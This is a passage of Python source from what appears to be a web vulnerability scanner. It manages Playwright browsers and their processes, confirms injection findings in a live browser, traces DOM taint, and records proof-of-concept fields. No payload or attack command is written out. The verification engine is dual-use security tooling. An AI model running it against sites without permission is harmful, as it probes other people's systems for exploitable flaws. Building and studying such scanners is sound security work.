    out = []
    count = {}
    seen = set()
    later = []
    held = []
    assets = {}
    for pg in pages or []:
        u = pg.get("url") if isinstance(pg, dict) else pg
        if not u:
            continue
        parts = urlsplit(u)
        key = (parts.hostname, parts.path, parts.fragment.split("?")[0])
        if key in seen:
            continue
        seen.add(key)
        h = parts.hostname or ""
        rec = pg if isinstance(pg, dict) else {"url": u, "params": []}
        if per_host and _page_asset(parts.path):
            if assets.get(h, 0) < ASSET_PAGES:
                assets[h] = assets.get(h, 0) + 1
                held.append((h, rec))
            continue
        if per_host and count.get(h, 0) >= per_host:
            later.append((h, rec))
            continue
        count[h] = count.get(h, 0) + 1
        out.append(rec)
    for h, rec in held:
        if count.get(h, 0) < per_host:
            count[h] = count.get(h, 0) + 1
            out.append(rec)
    if not later:
        return out
    bonus = max(1, per_host // 2)
    routed = {}
    for h, rec in later:
        frag = urlsplit(rec["url"]).fragment
        if "=" not in frag or routed.get(h, 0) >= bonus:
            continue
        routed[h] = routed.get(h, 0) + 1
        out.append(rec)
    sigs = {pg.get("sig") for pg in out if pg.get("sig")}
    extra = {}
    fresh = per_host * NEW_CODE_PAGES
    for want_lead in (True, False):
        for h, rec in later:
            sig = rec.get("sig")
            if not sig or rec in out:
                continue
            if extra.get(h, 0) >= (bonus if sig in sigs else fresh):
                continue
            if want_lead and not rec.get("lead"):
                continue
            if not want_lead and sig in sigs:
                continue
            sigs.add(sig)
            extra[h] = extra.get(h, 0) + 1
            out.append(rec)
    return out


CONFIRM_FIELDS = ("verified", "verified_payload", "payload", "poc_payload", "confirm_marker",
                  "trigger", "how", "severity", "note", "screenshot", "verify_skip")


def _kill_tagged(tag):
    pids = []
    try:
        if os.name == "nt":
            ps = ("Get-CimInstance Win32_Process | Where-Object { $_.CommandLine -like '*%s*' "
                  "-and $_.Name -notlike 'powershell*' } | ForEach-Object { $_.ProcessId }" % tag)
            out = subprocess.run(["powershell", "-NoProfile", "-Command", ps],
                                 capture_output=True, text=True, timeout=60).stdout
            pids = [int(x) for x in out.split() if x.strip().isdigit()]
            for pid in pids:
                subprocess.run(["taskkill", "/PID", str(pid), "/T", "/F"],
                               capture_output=True, timeout=60)
        else:
            import signal
            for d in os.listdir("/proc"):
                if not d.isdigit():
                    continue
                try:
                    with open("/proc/%s/cmdline" % d, "rb") as fh:
                        if tag.encode() in fh.read():
                            pids.append(int(d))
                except Exception:
                    continue
            for pid in pids:
                try:
                    os.kill(pid, signal.SIGKILL)
                except Exception:
                    pass
    except Exception as exc:
        runlog.get().error("tarayici-oldurme", exc)
    return pids


def _nt_children(me):
    import ctypes
    from ctypes import wintypes

    class Entry(ctypes.Structure):
        _fields_ = [("dwSize", wintypes.DWORD), ("cntUsage", wintypes.DWORD),
                    ("th32ProcessID", wintypes.DWORD), ("th32DefaultHeapID", ctypes.c_size_t),
                    ("th32ModuleID", wintypes.DWORD), ("cntThreads", wintypes.DWORD),
                    ("th32ParentProcessID", wintypes.DWORD), ("pcPriClassBase", ctypes.c_long),
                    ("dwFlags", wintypes.DWORD), ("szExeFile", ctypes.c_wchar * 260)]

    k = ctypes.WinDLL("kernel32", use_last_error=True)
    k.CreateToolhelp32Snapshot.restype = wintypes.HANDLE
    k.CreateToolhelp32Snapshot.argtypes = (wintypes.DWORD, wintypes.DWORD)
    k.Process32FirstW.argtypes = (wintypes.HANDLE, ctypes.POINTER(Entry))
    k.Process32NextW.argtypes = (wintypes.HANDLE, ctypes.POINTER(Entry))
    k.CloseHandle.argtypes = (wintypes.HANDLE,)
    snap = k.CreateToolhelp32Snapshot(2, 0)
    if not snap or snap == wintypes.HANDLE(-1).value:
        return []
    pids = []
    try:
        e = Entry()
        e.dwSize = ctypes.sizeof(Entry)
        ok = k.Process32FirstW(snap, ctypes.byref(e))
        while ok:
            if e.th32ParentProcessID == me and e.th32ProcessID != me:
                pids.append(int(e.th32ProcessID))
            ok = k.Process32NextW(snap, ctypes.byref(e))
    finally:
        k.CloseHandle(snap)
    return pids


_JOB = None


def bind_children():
    global _JOB
    if os.name != "nt" or _JOB is not None:
        return _JOB is not None
    try:
        import ctypes
        from ctypes import wintypes

        class Basic(ctypes.Structure):
            _fields_ = [("PerProcessUserTimeLimit", ctypes.c_int64),
                        ("PerJobUserTimeLimit", ctypes.c_int64),
                        ("LimitFlags", wintypes.DWORD),
                        ("MinimumWorkingSetSize", ctypes.c_size_t),
                        ("MaximumWorkingSetSize", ctypes.c_size_t),
                        ("ActiveProcessLimit", wintypes.DWORD),
                        ("Affinity", ctypes.c_size_t),
                        ("PriorityClass", wintypes.DWORD),
                        ("SchedulingClass", wintypes.DWORD)]

        class Io(ctypes.Structure):
            _fields_ = [(n, ctypes.c_uint64) for n in
                        ("ReadOperationCount", "WriteOperationCount", "OtherOperationCount",
                         "ReadTransferCount", "WriteTransferCount", "OtherTransferCount")]

        class Ext(ctypes.Structure):
            _fields_ = [("Basic", Basic), ("Io", Io),
                        ("ProcessMemoryLimit", ctypes.c_size_t),
                        ("JobMemoryLimit", ctypes.c_size_t),
                        ("PeakProcessMemoryUsed", ctypes.c_size_t),
                        ("PeakJobMemoryUsed", ctypes.c_size_t)]

        k = ctypes.WinDLL("kernel32", use_last_error=True)
        k.CreateJobObjectW.restype = wintypes.HANDLE
        k.CreateJobObjectW.argtypes = (ctypes.c_void_p, wintypes.LPCWSTR)
        k.SetInformationJobObject.argtypes = (wintypes.HANDLE, ctypes.c_int, ctypes.c_void_p,
                                              wintypes.DWORD)
        k.AssignProcessToJobObject.argtypes = (wintypes.HANDLE, wintypes.HANDLE)
        k.GetCurrentProcess.restype = wintypes.HANDLE
        k.CloseHandle.argtypes = (wintypes.HANDLE,)
        job = k.CreateJobObjectW(None, None)
        if not job:
            return False
        info = Ext()
        info.Basic.LimitFlags = 0x2000
        if not k.SetInformationJobObject(job, 9, ctypes.byref(info), ctypes.sizeof(info)) or \
                not k.AssignProcessToJobObject(job, k.GetCurrentProcess()):
            k.CloseHandle(job)
            return False
        _JOB = job
        return True
    except Exception:
        return False


_PLAYWRIGHTS = []


def user_stacks():
    import traceback
    out = []
    for pw in list(_PLAYWRIGHTS):
        try:
            fiber = pw._impl_obj._connection._dispatcher_fiber
            frame = fiber.parent.gr_frame
        except Exception:
            continue
        if frame is None:
            continue
        try:
            out.append("".join(traceback.format_stack(frame)))
        except Exception:
            continue
    return out


def _child_pids():
    me = os.getpid()
    pids = []
    try:
        if os.name == "nt":
            pids = _nt_children(me)
        else:
            kids = {}
            for d in os.listdir("/proc"):
                if not d.isdigit():
                    continue
                try:
                    with open("/proc/%s/stat" % d) as fh:
                        ppid = int(fh.read().rsplit(")", 1)[1].split()[1])
                    kids.setdefault(ppid, []).append(int(d))
                except Exception:
                    continue
            todo = list(kids.get(me, []))
            while todo:
                pid = todo.pop()
                pids.append(pid)
                todo.extend(kids.get(pid, []))
    except Exception:
        pass
    return pids


def _kill_pids(pids):
    for pid in pids:
        try:
            if os.name == "nt":
                subprocess.Popen(["taskkill", "/PID", str(pid), "/T", "/F"],
                                 stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL,
                                 stdin=subprocess.DEVNULL,
                                 creationflags=getattr(subprocess, "CREATE_NO_WINDOW", 0))
            else:
                import signal
                os.kill(pid, signal.SIGKILL)
        except Exception:
            pass


START_LIMIT = 240.0
RECYCLE_PAGES = 100
DRIVER_LOST = "tarayici surucusu koptu"


class DriverLost(RuntimeError):
    pass


def _lost_error(exc):
    if isinstance(exc, DriverLost):
        return True
    m = str(exc or "").lower()
    return "connection closed" in m or "inside the asyncio loop" in m


def start_playwright():
    from playwright.sync_api import sync_playwright
    cm = sync_playwright()
    pw = cm.start()
    try:
        pw._xpars_cm = cm
    except Exception:
        pass
    del _PLAYWRIGHTS[:-3]
    _PLAYWRIGHTS.append(pw)
    return pw


def _transport(pw):
    for get in (lambda: pw._impl_obj._connection._transport,
                lambda: pw._xpars_cm._client._transport):
        try:
            tr = get()
        except Exception:
            continue
        if tr is not None:
            return tr
    return None


def _driver_gone(pw):
    try:
        if pw._impl_obj._connection._closed_error is not None:
            return True
    except Exception:
        pass
    tr = _transport(pw)
    if tr is None:
        return False
    try:
        if tr.on_error_future.done():
            return True
    except Exception:
        pass
    try:
        return tr._proc.returncode is not None
    except Exception:
        return False


class SetupError(Exception):
    pass


def _setup_error(exc):
    if isinstance(exc, (ImportError, SetupError)):
        return True
    m = str(exc).lower()
    return "executable doesn't exist" in m or "playwright install" in m


def _crash_error(exc):
    if exc is None:
        return False
    m = str(exc).lower()
    return "crash" in m or "has been closed" in m


def _ensure(pw):
    if _driver_gone(pw):
        raise DriverLost(DRIVER_LOST)


def _driver_pid(pw):
    tr = _transport(pw)
    try:
        return tr._proc.pid if tr is not None else None
    except Exception:
        return None


def _start_guard(stall_exit, label):
    if not stall_exit:
        return None
    tm = threading.Timer(START_LIMIT, stall_exit, (label,))
    tm.daemon = True
    tm.start()
    return tm


class _EngineBox:
    def __init__(self, kw, max_restarts=25, recycle=RECYCLE_PAGES):
        self.kw = dict(kw)
        if self.kw.get("cache", True) is True:
            self.kw["cache"] = rcache.ResCache()
        self.eng = None
        self.restarts = 0
        self.max_restarts = max_restarts
        self.recycle = recycle or 0
        self.used = 0
        self.recycled = 0
        self.mem_wait = 0.0

    def get(self):
        self.mem_wait += memguard.wait_room("dogrulama")
        if self.eng is not None and self.recycle and self.used >= self.recycle \
                and self.eng.alive():
            self.close("tarayici-yenileme")
            self.recycled += 1
        if self.eng is not None and not self.eng.alive():
            lost = self.eng.lost()
            self.close()
            if lost:
                se = self.kw.get("stall_exit")
                if se and self.kw.get("stall_hard"):
                    se("surucu-koptu")
                raise RuntimeError(DRIVER_LOST)
            self.restarts += 1
            if self.restarts > self.max_restarts:
                raise RuntimeError("tarayici %d kez yeniden baslatildi" % self.restarts)
        if self.eng is None:
            tm = _start_guard(self.kw.get("stall_exit"), "tarayici-acilis")
            e = Engine(**self.kw)
            try:
                self.eng = e.__enter__()
            except Exception as exc:
                try:
                    e.__exit__(None, None, None)
                except Exception:
                    pass
                _kill_tagged(e._tag)
                runlog.get().error("tarayici-acilis", exc)
                if _setup_error(exc):
                    raise SetupError("tarayici kurulu degil: %s" % str(exc).splitlines()[0])
                raise RuntimeError("tarayici acilamadi: %s" % str(exc).splitlines()[0])
            finally:
                if tm is not None:
                    tm.cancel()
            self.used = 0
        self.used += 1
        return self.eng

    def close(self, label="tarayici-kapatma"):
        if self.eng is not None:
            eng = self.eng
            self.eng = None
            eng.begin(label)
            try:
                eng.__exit__(None, None, None)
            except Exception:
                pass
            eng.end()
            eng._stop.set()


def _log_confirm(f, eng):
    rl = runlog.get()
    if not rl.active:
        return
    ev = {"m": f.get("method"), "u": f.get("url"), "p": f.get("param"),
          "ctx": f.get("context"), "sayfa_kodu": getattr(eng, "_status", None)}
    for x in CONFIRM_FIELDS:
        if x in f and x not in ("screenshot",):
            ev[x] = f[x]
    if f.get("poc"):
        ev["poc"] = f["poc"]
    rl.event("dogrulama", **ev)


def downgrade_unverified(findings, supported):
    if not supported:
        return 0
    n = 0
    for f in findings or []:
        if f.get("confidence") == "confirmed" and not f.get("verified") \
                and not f.get("verify_skip"):
            f["confidence"] = "unconfirmed"
            f["note"] = ((f.get("note") + "; ") if f.get("note") else "") + \
                "statik baglam somurulebilir gorundu ama tarayicida tetiklenmedi"
            n += 1
    return n


def finding_key(f):
    return "%s %s %s %s" % ((f.get("method") or "GET").upper(), f.get("url", ""),
                            f.get("param", ""), f.get("context", ""))


STATIC_FIELDS = CONFIRM_FIELDS + ("poc", "verified_via")


def static_key(d):
    return "STATIK %s %s %s" % ((d.get("url") or "").split("#")[0],
                                ",".join(sorted(str(x) for x in d.get("sources") or [])),
                                ",".join(sorted(str(x) for x in d.get("sinks") or []))[:300])


def _key_url(k):
    k = str(k or "")
    if not k.startswith("http"):
        parts = k.split(" ", 2)
        k = parts[1] if len(parts) > 1 else ""
    return k.split("#")[0]


def run(findings, dom=None, timeout=8.0, headless=True, capture=False,
        storage_state=None, auth_headers=None, dom_wait=2000, pages=None,
        taint_per_host=40, dom_brute_cap=30, on_progress=None, user_agent=None,
        extra_headers=None, rps=0.0, done_confirm=None, on_confirm=None,
        done_pages=None, on_page=None, stall_limit=None, stall_exit=None,
        on_confirm_start=None, on_page_start=None, stall_hard=False,
        stalled=None, retry=None, on_retry_start=None,
        recycle=RECYCLE_PAGES) -> dict:
    dom = dom if dom is not None else []
    done_confirm = done_confirm or {}
    done_pages = done_pages or {}
    stalled = list(stalled or [])
    retry = set(retry or [])
    hung = {_key_url(k) for k in stalled}
    dead = {_key_url(k) for k in stalled if k not in retry}
    f_targets = [f for f in findings if (f.get("method") or "GET").upper() in VERIFY_METHODS]
    taint_pages = _pick_pages(pages, taint_per_host)
    n_pages = len(_pick_pages(pages, 0))
    summary = {
        "supported": available(),
        "confirmed": 0, "candidates": len(f_targets),
        "dom_confirmed": 0, "dom_candidates": 0,
        "taint_pages": len(taint_pages), "taint_hits": 0,
        "taint_pages_skipped": max(0, n_pages - len(taint_pages)),
        "taint_hits_skipped": 0, "resumed": 0, "retried": 0, "retry_ok": 0,
        "stalled_pages": [],
    }
    if not summary["supported"]:
        return summary
    if not f_targets and not taint_pages and not dom:
        return summary
    static_new = list(dom)
    note_gadgets(findings)
    _WRITERS.clear()
    box = _EngineBox(dict(timeout=timeout, headless=headless, capture=capture,
                          storage_state=storage_state, auth_headers=auth_headers,
                          dom_wait=dom_wait, user_agent=user_agent,
                          extra_headers=extra_headers, rps=rps, stall_limit=stall_limit,
                          stall_exit=stall_exit, stall_hard=stall_hard), recycle=recycle)
    tainted = set()
    again = []

    def check_crash(eng, err, label):
        if not eng.crashed(err):
            return False
        summary["browser_crashes"] = summary.get("browser_crashes", 0) + 1
        runlog.get().error("tarayici-coktu", err or RuntimeError("tarayici ya da sekme coktu"),
                           sayfa=label)
        return True

    def check_lost(eng, err, label):
        if not (eng.lost() or _lost_error(err)):
            return
        eng._lost = True
        summary["driver_lost"] = summary.get("driver_lost", 0) + 1
        runlog.get().error("surucu-koptu", err or RuntimeError(DRIVER_LOST), sayfa=label)
        if eng.stall_exit and eng.stall_hard:
            eng.stall_exit("surucu-koptu:%s" % label)
        raise RuntimeError(DRIVER_LOST)

    def confirm_one(f, k, start):
        eng = box.get()
        if start:
            start(k)
        f.pop("verify_skip", None)
        eng.begin(f.get("url"))
        err = None
        try:
            if eng.confirm_finding(f):
                summary["confirmed"] += 1
        except KeyboardInterrupt:
            raise
        except Exception as exc:
            err = exc
            f["verified"] = False
            runlog.get().error("dogrulama", exc, url=f.get("url"),
                               param=f.get("param"))
        finally:
            eng.end()
        check_lost(eng, err, f.get("url"))
        bad = check_crash(eng, err, f.get("url")) or eng._killed
        if eng._killed:
            f["verify_skip"] = "tarayici takildi, sayfa atlandi"
        elif bad:
            f["verified"] = False
            f["verify_skip"] = "tarayici coktu, sayfa yeniden denenecek"
        _log_confirm(f, eng)
        if on_confirm:
            on_confirm(k, {x: f[x] for x in CONFIRM_FIELDS if x in f})
        if on_progress:
            on_progress(f)
        return bad

    def taint_one(pg, start):
        eng = box.get()
        eng._last_trace = None
        eng._obs_status = None
        if start:
            start(pg["url"])
        eng.begin(pg["url"])
        err = None
        try:
            leads = eng.taint_page(pg["url"], pg.get("params") or [],
                                   static_path=bool(pg.get("path_src")),
                                   static_ref=bool(pg.get("ref_src")),
                                   origin_hints=pg.get("origin_hints") or [])
            summary["taint_hits_skipped"] += getattr(eng, "_taint_skipped", 0)
        except KeyboardInterrupt:
            raise
        except Exception as exc:
            err = exc
            leads = []
            runlog.get().error("dom-izleme", exc, url=pg.get("url"))
        finally:
            eng.end()
        check_lost(eng, err, pg["url"])
        crashed = check_crash(eng, err, pg["url"])
        if eng._killed:
            summary["taint_pages_stalled"] = summary.get("taint_pages_stalled", 0) + 1
        runlog.get().event("dom", u=pg["url"], iz=eng._last_trace,
                           takildi=bool(eng._killed), coktu=crashed,
                           bulgu=len(leads),
                           dogrulanan=sum(1 for x in leads if x.get("verified")))
        unreached = (not leads and err is None and not eng._killed and not crashed
                     and getattr(eng, "_obs_status", None) == 0
                     and not (eng._last_trace or {}).get("akis"))
        if unreached:
            summary["taint_pages_unreached"] = summary.get("taint_pages_unreached", 0) + 1
            runlog.get().event("sayfa-acilamadi", u=pg["url"])
        bad = eng._killed or crashed or unreached
        if on_page and not bad:
            on_page(pg["url"], leads)
        return leads, bad

    def add_leads(leads):
        for ld in leads:
            summary["taint_hits"] += 1
            if ld.get("verified"):
                summary["dom_confirmed"] += 1
                lp = urlsplit(ld["url"])
                tainted.add((lp.hostname, lp.path))
            dom.append(ld)
        if on_progress:
            for ld in leads:
                on_progress(ld)

    def static_one(d, k, start):
        eng = box.get()
        if start:
            start(k)
        d.pop("verify_skip", None)
        eng.begin(d.get("url"))
        err = None
        try:
            if eng.confirm_dom(d):
                summary["dom_confirmed"] += 1
        except KeyboardInterrupt:
            raise
        except Exception as exc:
            err = exc
            d["verified"] = False
            runlog.get().error("dom-statik", exc, url=d.get("url"))
        finally:
            eng.end()
        check_lost(eng, err, d.get("url"))
        bad = check_crash(eng, err, d.get("url")) or eng._killed
        if eng._killed:
            d["verify_skip"] = "tarayici takildi, sayfa atlandi"
        elif bad:
            d["verified"] = False
            d["verify_skip"] = "tarayici coktu, sayfa yeniden denenecek"
        runlog.get().event("dom-statik", u=d.get("url"), kaynak=d.get("sources"),
                           sink=d.get("sinks"), verified=bool(d.get("verified")),
                           poc=d.get("poc"), note=d.get("note"))
        if on_confirm:
            on_confirm(k, {x: d[x] for x in STATIC_FIELDS if x in d})
        if on_progress:
            on_progress(d)
        return bad

    try:
        for f in f_targets:
            k = finding_key(f)
            if k in done_confirm:
                f.update(done_confirm[k])
                summary["resumed"] += 1
                if f.get("verified"):
                    summary["confirmed"] += 1
                if k in retry:
                    again.append(("f", f, k))
                continue
            if confirm_one(f, k, on_confirm_start):
                again.append(("f", f, k))
        observed = {(urlsplit(pg["url"]).hostname, urlsplit(pg["url"]).path)
                    for pg in taint_pages}
        for pg in taint_pages:
            u = pg["url"]
            if u in done_pages:
                leads = [dict(x) for x in done_pages[u]]
                summary["resumed"] += 1
                if u in retry:
                    again.append(("t", pg, u))
                    sk = _key_url(u)
                    if sk not in summary["stalled_pages"]:
                        summary["stalled_pages"].append(sk)
            else:
                leads, killed = taint_one(pg, on_page_start)
                if killed:
                    hung.add(u.split("#")[0])
                    again.append(("t", pg, u))
                    sk = _key_url(u)
                    if sk not in summary["stalled_pages"]:
                        summary["stalled_pages"].append(sk)
            add_leads(leads)
        brute = []
        lite = []
        for d in static_new:
            dp = urlsplit(d.get("url") or "")
            path = (dp.hostname, dp.path)
            kinds = _dom_kinds(d.get("sources", []))
            if path in tainted and all(k in _TAINT_COVERED or k in _TAINT_STORED
                                       for k in kinds):
                d["superseded"] = True
                continue
            if not kinds:
                continue
            sinks_l = " ".join(d.get("sinks") or []).lower()
            if path in observed and all(k in _TAINT_COVERED for k in kinds) \
                    and "eval" not in sinks_l:
                d["_lite"] = True
                lite.append(d)
                continue
            brute.append(d)
        brute = brute + lite
        brute = brute[:dom_brute_cap] if dom_brute_cap else brute
        for d in lite:
            if d not in brute:
                d.pop("_lite", None)
                d["note"] = LITE_NOTE
        summary["dom_candidates"] = len(brute) + summary["taint_hits"]
        for d in brute:
            k = static_key(d)
            u = (d.get("url") or "").split("#")[0]
            if k in done_confirm:
                d.update(done_confirm[k])
                summary["resumed"] += 1
                if d.get("verified"):
                    summary["dom_confirmed"] += 1
                if k in retry:
                    again.append(("s", d, k))
                continue
            if u in hung:
                d["verified"] = False
                d["verify_skip"] = "bu sayfada tarayici takildi, atlandi"
                runlog.get().event("takildi-atlandi", u=d.get("url"), yer="dom-statik")
                again.append(("s", d, k))
                continue
            if static_one(d, k, on_confirm_start):
                hung.add(u)
                again.append(("s", d, k))
        for d in dom:
            if d.get("store_key") and d.get("verified") and d.get("precondition") \
                    and _WRITERS:
                eng = box.get()
                eng.begin(d.get("url"))
                try:
                    eng.chain_stored(d)
                except KeyboardInterrupt:
                    raise
                except Exception as exc:
                    if _lost_error(exc):
                        raise
                finally:
                    eng.end()
        for kind, obj, k in again:
            u = _key_url(k)
            if u in dead:
                continue
            summary["retried"] += 1
            runlog.get().event("yeniden-deneme", u=u, tur=kind)
            if kind == "f":
                killed = confirm_one(obj, k, on_retry_start)
            elif kind == "t":
                leads, killed = taint_one(obj, on_retry_start)
                if not killed:
                    add_leads(leads)
                    if u in summary["stalled_pages"]:
                        summary["stalled_pages"].remove(u)
            else:
                killed = static_one(obj, k, on_retry_start)
            if killed:
                dead.add(u)
            else:
                summary["retry_ok"] += 1
    except KeyboardInterrupt:
        summary["interrupted"] = True
    except RuntimeError as exc:
        summary["aborted"] = str(exc)
        runlog.get().error("dogrulama-durdu", exc)
    finally:
        box.close()
        summary["browser_restarts"] = box.restarts
        summary["browser_recycles"] = box.recycled
        if box.mem_wait:
            summary["memory_wait_s"] = round(box.mem_wait, 1)
    dom[:] = [d for d in dom if not d.get("superseded")]
    return summary
